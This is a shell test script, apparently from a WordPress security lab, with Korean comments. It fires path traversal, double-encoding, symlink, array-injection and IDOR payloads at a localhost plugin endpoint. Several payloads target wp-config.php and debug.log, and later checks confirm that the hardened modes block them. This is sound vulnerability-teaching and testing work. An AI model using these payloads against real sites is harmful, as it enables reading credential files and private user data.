#!/bin/sh
# 사용: sh test-payloads.sh   (컨테이너 실행 후)
U="http://127.0.0.1:8080/wp-admin/admin-ajax.php"
t() { # mode  file(raw, 이미 URL 인코딩된 값)  설명
  printf '%-4s %-62s => ' "$1" "$3"
  curl -s -g "$U?action=seclab_read&mode=$1&file=$2" | head -c 90 | tr '\n' ' '
  echo
}
echo "### 취약 패턴 확인 (wp-content/uploads/sec-lab/ 기준)"
t 1  '../sec-lab-private/secret.txt'                     '1  ../ 형제 폴더'
t 1  '../../../wp-config.php'                            '1  wp-config.php'
t 1  '../../debug.log'                                   '1  wp-content/debug.log'
t 2  '....//sec-lab-private/secret.txt'                  '2  ....//'
t 3  '%252e%252e%252fsec-lab-private%252fsecret.txt'     '3  이중 인코딩'
t 4  '../sec-lab-private/secret.txt'                     '4  형제 디렉터리 접두사'
t 5  'evil_link'                                         '5  symlink'
t 6  '/var/www/html/wp-config.php'                       '6  절대 경로 (wp-config.php)'
t 7  '../sec-lab-private/secret.txt'                     '7  wp_normalize_path'
t 8  'evil_link'                                         '8  validate_file + symlink'
t 9  '.%5C./sec-lab-private/secret.txt'                  '9  wp_unslash 2회'
t 10 'private_other_user.txt'                            '10 비로그인 IDOR'
t 11 'evil_link'                                         '11 basename + symlink'
t 12 '.'                                                 '12 디렉터리 "."'
printf '%-4s %-62s => ' 12 '12 배열 주입 file[]=x'
curl -s -g "$U?action=seclab_read&mode=12&file[]=x" | sed 's/<[^>]*>//g' | grep -m1 -o 'TypeError[^.]*\|critical error[^.]*\|strlen[^.]*' | head -c 120; echo
t 13 'link_to_other_user'                                '13 내부 symlink'
t 14 'xss.html'                                          '14 HTML 그대로 서빙'
echo
echo "### 방어 패턴 확인 (차단되어야 정상)"
t 15 '../sec-lab-private/secret.txt'                     '15 traversal'
t 15 '../../../wp-config.php'                            '15 wp-config.php'
t 15 'evil_link'                                         '15 symlink'
t 15 'normal.txt'                                        '15 정상 (octet-stream)'
t 16 '22222222-2222-4222-8222-222222222222'              '16 타인 파일 ID'
t 16 '../sec-lab-private/secret.txt'                     '16 비UUID'
t 16 '11111111-1111-4111-8111-111111111111'              '16 정상 ID'
